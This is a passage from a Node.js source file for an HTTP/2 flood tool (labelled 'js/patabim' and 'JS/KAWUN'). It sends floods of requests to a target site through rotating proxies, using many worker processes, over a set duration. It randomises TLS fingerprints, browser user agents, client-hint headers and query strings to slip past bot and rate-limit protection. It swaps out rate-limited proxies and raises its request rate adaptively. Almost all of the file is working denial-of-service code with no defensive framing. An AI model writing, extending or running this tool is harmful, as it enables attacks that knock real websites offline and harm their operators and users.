                     secure: true,
                     session: crypto.randomBytes(64),
                     minVersion: 'TLSv1.2',
                     maxVersion: 'TLSv1.3',
                     ecdhCurve: ja3Fingerprint.curves.join(':'),
                     supportedVersions: ['TLSv1.3', 'TLSv1.2'],
                     supportedGroups: ja3Fingerprint.curves.join(':'),
                     applicationLayerProtocolNegotiation: ja3Fingerprint.extensions.includes('16') ? ['h2', 'http/1.1'] : ['h2'],
                     rejectUnauthorized: false,
                     fingerprint: fingerprint
                });
}

function generateJA3xFingerprint() {
    const components = {
        sslVersions: ['771', '770', '769'],
        cipherSuites: [
            '4865', '4866', '4867', 
            '49195', '49199', 
            '49171', '49172'
        ],
        extensions: [
            '0', '11', '10', 
            '35', '16', '23', 
            '65281', '43'
        ],
        ellipticCurves: [
            '29', '23', '24', 
            '256', '257'
        ],
        ellipticCurveFormats: ['0', '1']
    };

    const randomSelect = (arr, min, max) => 
        shuffle(arr).slice(0, min + Math.floor(Math.random() * (max - min + 1)));

    return {
        ja3: {
            version: components.sslVersions[0],
            ciphers: randomSelect(components.cipherSuites, 3, 5).join('-'),
            extensions: randomSelect(components.extensions, 4, 7).join('-'),
            curves: randomSelect(components.ellipticCurves, 2, 4).join('-'),
            formats: randomSelect(components.ellipticCurveFormats, 1, 2).join('-')
        },
        fingerprint: crypto.randomBytes(16).toString('hex')
    };
}

function shuffle(array) {
    return array.sort(() => Math.random() - 0.5);
}

function randomQueryParams() {
    const paramTypes = {
        search: ['q', 'query', 'search', 'keyword'],
        pagination: ['page', 'limit', 'offset', 'start'],
        sorting: ['sort', 'order', 'direction'],
        filtering: ['filter', 'category', 'type', 'status']
    };

    const params = [];
    const paramCount = Math.floor(Math.random() * 5) + 1;

    for (let i = 0; i < paramCount; i++) {
        const typeKeys = Object.keys(paramTypes);
        const randomType = paramTypes[typeKeys[Math.floor(Math.random() * typeKeys.length)]];
        const key = randomType[Math.floor(Math.random() * randomType.length)];
        
        const valueGenerators = {
            string: () => randomString(5, 10),
            number: () => Math.floor(Math.random() * 1000),
            boolean: () => Math.random() > 0.5,
            complex: () => {
                const complexTypes = ['uuid', 'timestamp', 'base64'];
                const type = complexTypes[Math.floor(Math.random() * complexTypes.length)];
                
                switch(type) {
                    case 'uuid':
                        return crypto.randomUUID();
                    case 'timestamp':
                        return Date.now();
                    case 'base64':
                        return crypto.randomBytes(8).toString('base64');
                }
            }
        };

        const valueType = Object.keys(valueGenerators)[Math.floor(Math.random() * Object.keys(valueGenerators).length)];
        const value = valueGenerators[valueType]();

        params.push(`${key}=${encodeURIComponent(value)}`);
    }

    return params.join('&');
}

function randomHexQuery() {
    const paramCount = Math.floor(Math.random() * 3) + 1; 
    const params = [];

    for (let i = 0; i < paramCount; i++) {

        const key = '0x' + crypto.randomBytes(Math.floor(Math.random() * 3) + 2).toString('hex');

        const value = '0x' + crypto.randomBytes(Math.floor(Math.random() * 3) + 2).toString('hex');

        params.push(`${key}=${value}`);
    }

    return params.join('&');
}
function randomHeaders() {
    const headerCategories = {
        tracking: [
            'X-Requested-With',
            'X-Correlation-ID',
            'X-Trace-ID'
        ],
        custom: [
            'X-Custom-Header',
            'X-Application-Key',
            'X-Client-ID',
            'X-Session-Token'
        ],
        performance: [
            'X-Response-Time',
            'X-Cache-Control',
            'X-Rate-Limit-Remaining',
            'X-Proxy-ID'
        ],
        security: [
            'X-Security-Token',
            'X-Origin-IP',
            'X-Authenticated-User',
            'X-Access-Level'
        ]
    };

    const headers = {};
    const headerCount = Math.floor(Math.random() * 4) + 2;

    for (let i = 0; i < headerCount; i++) {
        const categoryKeys = Object.keys(headerCategories);
        const randomCategory = headerCategories[categoryKeys[Math.floor(Math.random() * categoryKeys.length)]];
        
        const headerKey = randomCategory[Math.floor(Math.random() * randomCategory.length)];
        
        const valueGenerators = {
            ipv4: () => `${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}`,
            token: () => crypto.randomBytes(16).toString('hex'),
            timestamp: () => new Date().toISOString(),
            randomString: () => randomString(10, 20),
            uuid: () => crypto.randomUUID()
        };

        const valueType = Object.keys(valueGenerators)[Math.floor(Math.random() * Object.keys(valueGenerators).length)];
        const headerValue = valueGenerators[valueType]();

        headers[headerKey] = headerValue;
    }

    return headers;
}

function randomString(minLength, maxLength) {
    const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    return Array.from(
        crypto.randomBytes(length), 
        x => characters[x % characters.length]
    ).join('');
}

class CookieJar {
    constructor() {
        this.cookies = new Map();
        this.cookieMetadata = new Map();
    }

    setCookie(cookieString, domain) {
        const cookies = cookieString.split(';').map(cookie => cookie.trim());
        const now = Date.now();

        cookies.forEach(cookie => {
            const [nameValue, ...attributes] = cookie.split(';');
            const [name, value] = nameValue.split('=');
            const key = `${domain}:${name.trim()}`;

            const parsedAttributes = this._parseCookieAttributes(attributes);

            this.cookies.set(key, value.trim());
            this.cookieMetadata.set(key, {
                domain: domain,
                path: parsedAttributes.path || '/',
                expires: parsedAttributes.expires ? new Date(parsedAttributes.expires).getTime() : null,
                httpOnly: parsedAttributes.httpOnly || false,
                secure: parsedAttributes.secure || false,
                sameSite: parsedAttributes.sameSite || 'Lax',
                created: now
            });
        });

        this._cleanupExpiredCookies();
    }

    getCookieHeader(domain) {
        const now = Date.now();
        const validCookies = [];

        for (const [key, value] of this.cookies.entries()) {
            if (key.startsWith(`${domain}:`)) {
                const metadata = this.cookieMetadata.get(key);
                
                if (metadata && 
                    (!metadata.expires || metadata.expires > now) &&
                    (!metadata.secure || window.location.protocol === 'https:')) {
                    validCookies.push(`${key.split(':')[1]}=${value}`);
                }
            }
        }

        return validCookies.join('; ');
    }

    _parseCookieAttributes(attributes) {
        const parsedAttributes = {};

        attributes.forEach(attr => {
            const [name, value] = attr.trim().split('=');
            switch (name.toLowerCase()) {
                case 'expires':
                    parsedAttributes.expires = value;
                    break;
                case 'path':
                    parsedAttributes.path = value;
                    break;
                case 'domain':
                    parsedAttributes.domain = value;
                    break;
                case 'httponly':
                    parsedAttributes.httpOnly = true;
                    break;
                case 'secure':
                    parsedAttributes.secure = true;
                    break;
                case 'samesite':
                    parsedAttributes.sameSite = value;
                    break;
            }
        });

        return parsedAttributes;
    }

    _cleanupExpiredCookies() {
        const now = Date.now();
        
        for (const [key, metadata] of this.cookieMetadata.entries()) {
            if (metadata.expires && metadata.expires < now) {
                this.cookies.delete(key);
                this.cookieMetadata.delete(key);
            }
        }
    }

    clearCookies(domain) {
        for (const key of this.cookies.keys()) {
            if (key.startsWith(`${domain}:`)) {
                this.cookies.delete(key);
                this.cookieMetadata.delete(key);
            }
        }
    }

    getCookieCount(domain) {
        return Array.from(this.cookies.keys())
            .filter(key => key.startsWith(`${domain}:`))
            .length;
    }
}

const cookieJar = new CookieJar();

function debugRedirect(info) {
    if (options.redirect) {
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Status: ${info}`);
    }
}

function debugAdaptive(status,color) {
    if (options.debug && options.adaptive) {
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Status: ${status} ${colorsascii.fg.white}| Rate: \x1b[38;2;255;255;0m${rate}`);
    }
}

function debugStealth(delay) {
    if (options.debug && options.stealth) {
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Random Delay: ${delay}ms`);
    }
}
function saveProxy(proxy) {
    const proxyStr = proxy;
    const file = "0xc0.txt";

    if (!fs.existsSync(file)) {
        fs.writeFileSync(file, proxyStr + "\n");
    } else {
        const content = fs.readFileSync(file, "utf8");
        if (!content.includes(proxyStr)) {
            fs.appendFileSync(file, proxyStr + "\n");
        }
    }
}
function saveProxyx(proxy) {
    const proxyStr = proxy;
    const file = "cfbv3.txt";

    if (!fs.existsSync(file)) {
        fs.writeFileSync(file, proxyStr + "\n");
    } else {
        const content = fs.readFileSync(file, "utf8");
        if (!content.includes(proxyStr)) {
            fs.appendFileSync(file, proxyStr + "\n");
        }
    }
}
let requestCount = 0;
// bak sakin gulme bak sakin diyorum
const rnd_140 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_140_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_139 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_139_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_138 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_138_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_137 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_137_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_136 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_136_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_135 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_135_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_131 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_131_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_130 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_130_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_129 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_129_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_128 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_128_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_127 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_127_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_126 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_126_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;

const chromeVersions = [
    "140.0."+rnd_140+"."+rnd_140_last,
    "139.0."+rnd_139+"."+rnd_139_last,
    "138.0."+rnd_138+"."+rnd_138_last,
    "137.0."+rnd_137+"."+rnd_137_last,
    "136.0."+rnd_136+"."+rnd_136_last,
    "135.0."+rnd_135+"."+rnd_135_last,
    "131.0."+rnd_131+"."+rnd_131_last,
    "130.0."+rnd_130+"."+rnd_130_last,
    "126.0."+rnd_126+"."+rnd_126_last,
    "127.0."+rnd_127+"."+rnd_127_last,
    "128.0."+rnd_128+"."+rnd_128_last,
    "129.0."+rnd_129+"."+rnd_129_last
];

const secChUaMap = {
    "126":`"Not/A)Brand";v="8", "Chromium";v="126", "Google Chrome";v="126"`,
"127":`"Not)A;Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"`,
"128": `"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`,
"129":`"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"`,
    "130": `"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"`,
    "131": `"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"`,
    "135": `"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"`,
    "136": `"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"`,
    "137": `"Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"`,
    "138": `"Not)A;Brand";v="8", "Chromium";v="138", "Google Chrome";v="138"`,
    "139": `"Not;A=Brand";v="99", "Google Chrome";v="139", "Chromium";v="139"`,
    "140": `"Chromium";v="140", "Not=A?Brand";v="24", "Google Chrome";v="140"`
};

const fullVersionMap = {
        "126":`"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="126.0.${rnd_126}.${rnd_126_last}", "Chromium";v="126.0.${rnd_126}.${rnd_126_last}"`,
"127":`"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="127.0.${rnd_127}.${rnd_127_last}", "Chromium";v="127.0.${rnd_127}.${rnd_127_last}"`,
"128": `"Chromium";v="128.0.${rnd_128}.${rnd_128_last}", "Not;A=Brand";v="24.0.0.0", "Google Chrome";v="128.0.${rnd_128}.${rnd_128_last}"`,
"129":`"Google Chrome";v="129.0.${rnd_129}.${rnd_129_last}", "Not=A?Brand";v="8.0.0.0", "Chromium";v="129.0.${rnd_129}.${rnd_129_last}"`,
    "130": `"Chromium";v="130.0.${rnd_130}.${rnd_130_last}", "Google Chrome";v="130.0.${rnd_130}.${rnd_130_last}", "Not?A_Brand";v="99.0.0.0"`,
    "131": `"Google Chrome";v="131.0.${rnd_131}.${rnd_131_last}", "Chromium";v="131.0.${rnd_131}.${rnd_131_last}", "Not_A Brand";v="24.0.0.0"`,
    "135": `"Google Chrome";v="135.0.${rnd_135}.${rnd_135_last}", "Not-A.Brand";v="8.0.0.0", "Chromium";v="135.0.${rnd_135}.${rnd_135_last}"`,
    "136": `"Chromium";v="136.0.${rnd_136}.${rnd_136_last}", "Google Chrome";v="136.0.${rnd_136}.${rnd_136_last}", "Not.A/Brand";v="99.0.0.0"`,
    "137": `"Google Chrome";v="137.0.${rnd_137}.${rnd_137_last}", "Chromium";v="137.0.${rnd_137}.${rnd_137_last}", "Not/A)Brand";v="24.0.0.0"`,
    "138": `"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.${rnd_138}.${rnd_138_last}", "Google Chrome";v="138.0.${rnd_138}.${rnd_138_last}"`,
    "139": `"Not;A=Brand";v="99.0.0.0", "Google Chrome";v="139.0.${rnd_139}.${rnd_139_last}", "Chromium";v="139.0.${rnd_139}.${rnd_139_last}"`,
    "140": `"Chromium";v="140.0.${rnd_140}.${rnd_140_last}", "Not=A?Brand";v="24.0.0.0", "Google Chrome";v="140.0.${rnd_140}.${rnd_140_last}"`
};

const boklar = [
    { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" },
    { name: "X11; Linux x86_64", platform: "Linux", mobile: "?0" },
    { name: "Macintosh; Intel Mac OS X 10_15_7", platform: "macOS", mobile: "?0" },
    { name: "Linux; Android 14; Pixel 7", platform: "Android", mobile: "?1" },
    { name: "Linux; Android 13; Samsung Galaxy S23", platform: "Android", mobile: "?1" },
    { name: "iPhone; CPU iPhone OS 17_0 like Mac OS X", platform: "iOS", mobile: "?1" }

];

function maymuncukrootkawun() {
    const version = chromeVersions[Math.floor(Math.random() * chromeVersions.length)];
    const major = version.split('.')[0];
    let os = boklar[Math.floor(Math.random() * boklar.length)];

    let userAgent;
    let secChUa = secChUaMap[major];
    let fullVersionList = fullVersionMap[major];
    let secChFetchSite = "none";

    if (os.platform === "Android") {
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Mobile Safari/537.36`;
} else if (os.platform === "iOS") {
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/${major}.0.0.0 Mobile/15E148 Safari/604.1`;
} else {

    const r = Math.random();
if (r < 0.60) {

    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36`;
} else if (r < 0.77) {

    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36 Edg/${major}.0.0.0`;
    secChUa = secChUa.replace("Google Chrome", "Microsoft Edge");
    fullVersionList = fullVersionList.replace("Google Chrome", "Microsoft Edge");
} else if (r < 0.99) {
 
    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36`;
    secChUa = secChUa.replace("Google Chrome", "Brave");
    fullVersionList = fullVersionList.replace("Google Chrome", "Brave");
} else {

    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 OPR/122.0.0.0`;
    secChUa = `"Not)A;Brand";v="8", "Chromium";v="138", "Opera";v="122"`;
    fullVersionList = `"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.7204.251", "Opera";v="122.0.5643.17"`;
}
}


    const secChUaPlatform = `"${os.platform}"`;
    const secChUaMobile = os.mobile;


    
    return {
        userAgent,
        secChUa,
        secChUaPlatform,
        secChUaMobile,
        fullVersionList
    };
}



async function attack() {
    statusStats = {}
    if (options.end && requestCount >= options.end) {
        console.log("Reached the specified number of requests. Stopping.");
        process.exit(0);
    }

    const currentTime = Date.now();
    ratelimit = ratelimit.filter(limit => currentTime - limit.timestamp <= 60000);

    let proxy;
    do {
        proxy = proxies[Math.floor(Math.random() * proxies.length)].split(':');
    } while (ratelimit.some(limit => limit.proxy === proxy[0] && (Date.now() - limit.timestamp) < 60000));

    const agent = new http.Agent({
        keepAlive: true,
        maxFreeSockets: Infinity,
        keepAliveMsecs: Infinity,
        maxSockets: Infinity,
        maxTotalSockets: Infinity
    });

   http.request({
    host: proxy[0],
    port: proxy[1],
    agent,
    method: 'CONNECT',
   
    path: `${parsed.hostname}:443`,
    headers: {
        'Host': `${parsed.hostname}:443`,
        'Proxy-Connection': 'Keep-Alive',
        'Connection': 'Keep-Alive',
    }
}).on("connect", async (res, socket) => {
    let color = colorsascii.fg.reset;
     if(res.statusCode >= 200 && res.statusCode < 300) {
                           color = colorsascii.fg.green;                       
                        } else if (res.statusCode == 404){
                            color = colorsascii.fg.green;  
                        }
                        else if (res.statusCode == 403 || res.statusCode == 429){
                            color = colorsascii.fg.red;  
                        }
                        else if(res.statusCode >= 400 && res.statusCode < 500) {
                            color = colorsascii.fg.green;                             
                        } else if(res.statusCode >= 500) {
                            color = colorsascii.fg.cyan;                             
                        } else {
                            color = colorsascii.fg.white;                               
                        }

                                   if (options.debug){
   // console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Proxy Connection Status: ${color}${res.statusCode}${colorsascii.fg.white} | \x1b[38;5;208m${proxy[0]}:${proxy[1]}${colorsascii.fg.white}`)
        
                                   }
                                   if (res.statusCode === 200) {
            const ua = maymuncukrootkawun();
            const randomParams = randomHexQuery();
            const additionalHeaders = randomHeaders();
            // Sİmdi burayı eger function request(retryCount = 0) { altına alırsan her req farklı headers gider almazsan rate basına degisir req basına degismez
            
            
            socket.setKeepAlive(true, 100000);
            const tlsSocket = createTLSSocket(parsed, socket);

            tlsSocket.on('secureConnect', async () => {
               // headers["ja3"] = generateJA3Fingerprint();
            });

            tlsSocket.on('error', () => {});


            const client = http2.connect(parsed.href, {
                createConnection: () => tlsSocket,
                initialWindowSize: 6291456,
                settings: {
                    headerTableSize: 65536,
                    maxConcurrentStreams: 100,
                    initialWindowSize: 6291456,
                    maxHeaderListSize: 262144,
                    enablePush: false,
                },
            }, async () => {
                function request(retryCount = 0) {
                        const chromeHeaders = maymuncukrootkawun();
                        const chromeHeadersx = maymuncukrootkawun();

    //console.log(headers)

            
            const pathcer = [
                () => {
                    headers[":path"] = headers[":path"].replace(/^\//, '/index.php?');
                },
                () => {
                    headers[":path"] += `&_=${Date.now()}`;
                },
                () => {
                    headers["user-agent"] = chromeHeadersx.userAgent;
                },
                () => {
                    headers["sec-ch-ua"] = chromeHeadersx.secChUa;
                    headers["sec-ch-ua-mobile"] = chromeHeadersx.secChUaMobile;
                    headers["sec-ch-ua-platform"] = chromeHeadersx.platform;
                }
            ];
                    let headers = { ":method": "GET", ":scheme": "https", ":authority": parsed.host, ":path": options.query ? `${parsed.pathname}?${randomParams}` : parsed.pathname,
 "user-agent": chromeHeaders.userAgent, 
 "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7", 
 "accept-encoding":"gzip, deflate, br, zstd",
  "accept-language": randomlangHeader(),
   "upgrade-insecure-requests": "1", 
   "cache-control": "max-age=0",
    "priority": "u=0, i", 
    "sec-ch-ua": chromeHeaders.secChUa,
     "sec-ch-ua-mobile": chromeHeaders.secChUaMobile, 
     "sec-ch-ua-platform": chromeHeaders.secChUaPlatform,
     "sec-ch-ua-full-version-list":chromeHeaders.fullVersionList,
      "sec-fetch-dest": "document", 
      "sec-fetch-mode": "navigate", 
      "sec-fetch-site": "none", 
      "sec-fetch-user": "?1", 
      "referer": randomrefererList(),
                //"origin": `https://${parsed.host}`,
               // "cookie": cookieJar.getCookieHeader(parsed.host),
      ...additionalHeaders 
      // 
      };
                    const length = 6; 
                    headers[":path"] = options.query ? (parsed.pathname + `?0x${(n=Math.floor(Math.random()*Math.pow(16,length))).toString(16).padStart(length,'0')}=0x${n.toString(16).padStart(length,'0')}`) : parsed.pathname;


                    if (client.destroyed) return;

                    if (retryCount > 0 && retryCount <= pathcer.length) {
                        pathcer[retryCount - 1]();
                    }

                    const req = client.request(headers);

                    req.on("response", (res) => {
                        const status = res[':status'];


                        if (!statusStats[status]) statusStats[status] = 0;
                        
                        statusStats[status]++;
                        
                         const colors = [
                            [7,140,255],[35,121,255],[63,102,255],[91,84,255],
                            [119,65,255],[147,46,255],[175,28,255],[203,9,255],
                            [217,0,255],[255,0,200]
                        ];

                        const dateStr = new Date().toLocaleTimeString();
                        let coloredDate = '';
                        for (let i = 0; i < dateStr.length; i++) {
                            const color = colors[i % colors.length];
                            coloredDate += `\x1b[38;2;${color[0]};${color[1]};${color[2]}m${dateStr[i]}`;
                        }
                        coloredDate += '\033[0m';
                        let color = colorsascii.fg.reset;

                        const cfCache = res['cf-cache-status'] ? res['cf-cache-status'].toUpperCase() : null;
                        
                        if(status >= 200 && status < 300) {
                           color = colorsascii.fg.green;                       
                        } else if (status == 404){
                            color = colorsascii.fg.green;  
                        }
                        else if (status == 403 || status == 429){
                            color = colorsascii.fg.red;  
                        }
                        else if(status >= 400 && status < 500) {
                            color = colorsascii.fg.green;                             
                        } else if(status >= 500) {
                            color = colorsascii.fg.cyan;                             
                        } else {
                            color = colorsascii.fg.white;                               
                        }
                        if (options.debug && (status !== 403 || status !== 429)){
                            saveProxy(`${proxy[0]}:${proxy[1]}`)
                           // console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] ${target} | Status: ${color}${status}${colorsascii.fg.white} | \x1b[38;5;208m${proxy[0]}:${proxy[1]} ${colorsascii.fg.white}`)
                            //console.log(`[${coloredDate}]${colorsascii.fg.white} \x1b[38;5;7m| \x1b[3mTarget\x1b[0m: [\x1b[0m${colorsascii.fg.blue}https://${parsed.hostname}${headers[":path"]}\x1b[0m] \x1b[38;5;7m| \x1b[3mStatus: \x1b[0m${color}${res[":status"]}${colorsascii.reset} \x1b[38;5;7m| \x1b[3mProxy: ${colorsascii.reset}[\x1b[4m${colorsascii.fg.cyan}${proxy[0]}:${proxy[1]}${colorsascii.reset}]`);
                        }
                        
                        if ((status === 403 || status === 429) && options.ratelimit) {
                            if (options.debug){
    //console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Proxy Ratelimited: ${color}${status}${colorsascii.fg.white} | \x1b[38;5;208m${proxy[0]}:${proxy[1]}${colorsascii.fg.white}`)
        
                                   }
                            ratelimit.push({ 
                                proxy: proxy, 
                                timestamp: Date.now(),
                                status: status
                            });

                            

                            if (retryCount < pathcer.length) {
                                setTimeout(() => request(retryCount + 1), Math.pow(2, retryCount) * 1000);
                            }

                            client.destroy();
                            return;
                        }

                        if (res['set-cookie']) {
                            cookieJar.setCookie(res['set-cookie'].join('; '), parsed.host);
                        }

                        if (options.redirect && (status >= 300 && status < 400) && res['location']) {
                            const newLocation = url.resolve(parsed.href, res['location']);
                            const newParsed = url.parse(newLocation);
                            //debugRedirect(newLocation+" Forwarded")
                            headers[":path"] = newParsed.path;
                            headers[":authority"] = newParsed.host;

                            request();
                        } else {
                            req.close();
                        }

                        if (options.adaptive) {
                            
                            if ((status !== 403 || status !== 429)) {
                                rate = Math.min(rate + 1, 100);
                            } else if ((status === 403 || status === 429)) {
                                rate = Math.max(rate - 1, 1);
                            }
                        }
                    }).on('error', () => {
                        

                        if (retryCount < 3) {
                            setTimeout(() => request(retryCount + 1), Math.pow(2, retryCount) * 1000);
                        }
                    }).end();

                    requestCount++;
                    const delay = Math.random() * 1000;
                    setTimeout(() => {
                        request();
                    }, delay / rate);
                }

                if (options.stealth) {
                    const delay = Math.random() * 1000;
                   // debugStealth(delay)
                    if (options.stealth) {
                        setTimeout(() => request(), delay);
        //console.log(`${colorsascii.fg.white}[\x1b[38;5;45mjs/patabim${colorsascii.fg.white}] Random Delay: ${delay}ms`);
    }
                    
                } else {
                    request();
                }
            }).on('error', (err) => {
                if (err.code === "ERR_HTTP2_GOAWAY_SESSION" || err.code === "ECONNRESET") {
                    client.destroy();
                }
            });
        }
    }).on("error", () => {}).end();
}
const label = '\x1b[38;2;0;255;0mINFO\033[0m';
function timestamp() {
    return new Date()
        .toLocaleTimeString("tr-TR", { hour12: false }); // HH:MM:SS
}

if (cluster.isMaster) {
    const workers = new Map();
    process.stdin.resume();
    console.log(`${colorsascii.reset}[${colorsascii.fg.green}INFO${colorsascii.reset}] Starting attack...`);

    for (let i = 0; i < threads; i++) {
        const worker = cluster.fork();
        workers.set(worker.id, {
            instance: worker,
            stats: {},
            startTime: Date.now()
        });
    }

    cluster.on('message', (worker, message) => {
    const workerData = workers.get(worker.id);
    if (workerData) {
        workerData.stats = message.stats || {};

    }
});


    cluster.on('exit', (worker, code, signal) => {
        if (signal !== 'SIGTERM') {
            const newWorker = cluster.fork();
            workers.set(newWorker.id, {
                instance: newWorker,
                stats: {},
                startTime: Date.now()
            });
        }
    });

if (options.debug) {
    setInterval(() => {
        const totalStats = {};

        for (const [workerId, workerData] of workers) {
            const stats = workerData.stats || {};
            for (const status in stats) {
                totalStats[status] = (totalStats[status] || 0) + stats[status];
            }
            workerData.stats = {};
        }


        const formatted = Object.entries(totalStats)
            .map(([code, count]) => {
                let color;


                const nCode = Number(code);

                if (!Number.isNaN(nCode) && nCode >= 200 && nCode < 300) {
                    color = colorsascii.fg.green;
                } else if (nCode === 404) {
                    color = colorsascii.fg.green; 
                } else if (nCode === 403 || nCode === 429) {
                    color = colorsascii.fg.red;
                } else if (!Number.isNaN(nCode) && nCode >= 400 && nCode < 500) {
                    color = colorsascii.fg.magenta;
                } else if (!Number.isNaN(nCode) && nCode >= 500) {
                    color = colorsascii.fg.cyan;
                } else {
                    color = colorsascii.fg.white;
                }

                return `${color}${code}${colorsascii.fg.white}: ${count}${colorsascii.reset}`;
            })
            .join(', ');

        // oFFF SIKILDIIIIIM
        const ts = timestamp();

        
        const statusOutput = (formatted && formatted.length > 0) ? `(${formatted})` : '(bisiyok)';
        if(statusOutput!="(bisiyok)"){
            console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/KAWUN${colorsascii.fg.white}] | ${ts} | Status: ${statusOutput}`);
        }

        

    }, 1000);
}
 setTimeout(() => {
        console.log(`${colorsascii.reset}[${colorsascii.fg.green}INFO${colorsascii.reset}] Finished attack...`);
        process.exit(0);
    }, duration * 1000);


} else {
    loadProxies();
    
    const attackInterval = setInterval(() => {
        for (let i = 0; i < rate; i++) {
            attack();
        }
    }, 1000);

    if (options.debug) {

        setInterval(() => {
            if (process.connected) {
               process.send({
                stats: statusStats
            });
            }
        }, 250);
    }

    setTimeout(() => {
        clearInterval(attackInterval);
        process.exit(0);
    }, duration * 1000);
}
